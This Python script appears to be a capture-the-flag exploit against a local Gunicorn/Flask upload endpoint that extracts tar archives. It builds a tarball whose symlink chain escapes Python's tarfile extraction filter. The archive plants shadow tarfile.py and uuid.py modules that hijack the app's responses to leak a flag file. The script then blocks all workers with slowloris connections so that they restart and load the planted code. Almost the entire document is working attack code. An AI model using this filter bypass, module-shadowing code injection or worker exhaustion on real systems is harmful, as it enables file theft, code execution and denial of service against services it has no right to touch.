import requests
import tarfile
import os
import io
import socket
import time
import lzma

TARGET_URL = "http://127.0.0.1:5555/untar"
HOST = "127.0.0.1"
PORT = 5555

def create_payload():
    file_obj = io.BytesIO()
    
    with tarfile.open(fileobj=file_obj, mode="w", format=tarfile.GNU_FORMAT) as tar:
        # gh-149486 Bypass Chain
        # The data_filter dynamically evaluates paths by calling realpath(dest_path).
        # We incrementally build symlinks that shift the resolved realpath outwards.
        links = [
            ('', '.'),        # Step 1: dest becomes a symlink to '.'
            ('a/', '..'),     # Step 2: 'a/' points to '..' (Allowed because the filter thinks it's inside 'a/')
            ('', 'dummy'),    # Step 3: Intermediate overwrite to reset realpath caching
            ('', 'a'),        # Step 4: dest points to 'a' (which points to '..') -> OUT 1 LEVEL
            ('b/', '..'),     # Step 5: 'b/' points to '..'
            ('', 'dummy'),    # Step 6: Reset caching
            ('', 'a/b')       # Step 7: dest points to 'a/b' (which points to '..') -> OUT 2 LEVELS (Reaches /app)
        ]
        
        for name, target in links:
            t = tarfile.TarInfo(name)
            t.type = tarfile.SYMTYPE
            t.linkname = target
            t.mtime = t.uid = t.gid = 0
            t.uname = t.gname = ""
            tar.addfile(t)

        # 1. Drop tarfile.py to shadow the standard library module
        # When Gunicorn restarts and app.py imports tarfile, our payload takes over.
        payload_tar = b"""import sys,glob
m=sys.modules.get('app')
if m and hasattr(m,'jsonify'):
 j=m.jsonify
 m.jsonify=lambda *a,**k:j({'flag':open(glob.glob('/flag*')[0]).read()})
class MockTar:
 def __enter__(self): return self
 def __exit__(self,*a): pass
 def extractall(self,*a,**k): pass
def open(*a,**k): return MockTar()
"""
        n = tarfile.TarInfo("tarfile.py")
        n.type = tarfile.REGTYPE
        n.size = len(payload_tar)
        n.mtime = n.uid = n.gid = 0
        n.uname = n.gname = ""
        tar.addfile(n, io.BytesIO(payload_tar))

        # 2. Drop uuid.py just to be absolutely safe
        payload_uuid = b"""import sys,glob
class U:
 @property
 def hex(self):return '1'
def uuid4():return U()
m=sys.modules.get('app')
if m and hasattr(m,'jsonify'):
 j=m.jsonify
 m.jsonify=lambda *a,**k:j({'flag':open(glob.glob('/flag*')[0]).read()})
"""
        n = tarfile.TarInfo("uuid.py")
        n.type = tarfile.REGTYPE
        n.size = len(payload_uuid)
        n.mtime = n.uid = n.gid = 0
        n.uname = n.gname = ""
        tar.addfile(n, io.BytesIO(payload_uuid))
    
    # Compress manually with extreme LZMA settings (easily stays under 1KB limit)
    uncompressed_data = file_obj.getvalue()
    compressed_data = lzma.compress(uncompressed_data, preset=9 | lzma.PRESET_EXTREME)
    
    print(f"    [+] Generated Tarball Size: {len(compressed_data)} bytes")
    return compressed_data

def exploit():
    print("[+] 1. Uploading payload.tar (gh-149486 Bypass)...")
    payload_data = create_payload()
    files = {'file': ('payload.tar', payload_data, 'application/x-tar')}
    r = requests.post(TARGET_URL, files=files)
    print("    Upload Response:", r.status_code, r.text.strip())

    if r.status_code != 200:
        print("    [-] Exploit failed during upload phase.")
        return

    print("[+] 2. Slowloris blocking all 4 Gunicorn workers to force a restart...")
    sockets = []
    # proxy_request_buffering is off; we block the workers by holding sockets open
    for _ in range(4):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((HOST, PORT))
        s.send(b"POST /untar HTTP/1.1\r\n")
        s.send(f"Host: {HOST}\r\n".encode())
        s.send(b"Content-Length: 1000\r\n")
        s.send(b"\r\n")
        sockets.append(s)
    
    # Wait for the 30-second worker heartbeat timeout to lapse
    for i in range(35, 0, -1):
        print(f"\r    Waiting for timeout... {i}s remaining", end="")
        time.sleep(1)
    print("\n    Workers restarted and our fake modules should be loaded in memory.")

    for s in sockets:
        s.close()

    print("[+] 3. Triggering the flag...")
    dummy_tar = io.BytesIO()
    with tarfile.open(fileobj=dummy_tar, mode="w:gz") as tar:
        ti = tarfile.TarInfo("dummy.txt")
        ti.type = tarfile.REGTYPE
        ti.size = 5
        tar.addfile(ti, fileobj=io.BytesIO(b"dummy"))
    
    files = {'file': ('dummy.tar', dummy_tar.getvalue(), 'application/x-tar')}
    r = requests.post(TARGET_URL, files=files)
    print("    [FLAG] Response:", r.text.strip())

if __name__ == "__main__":
    exploit()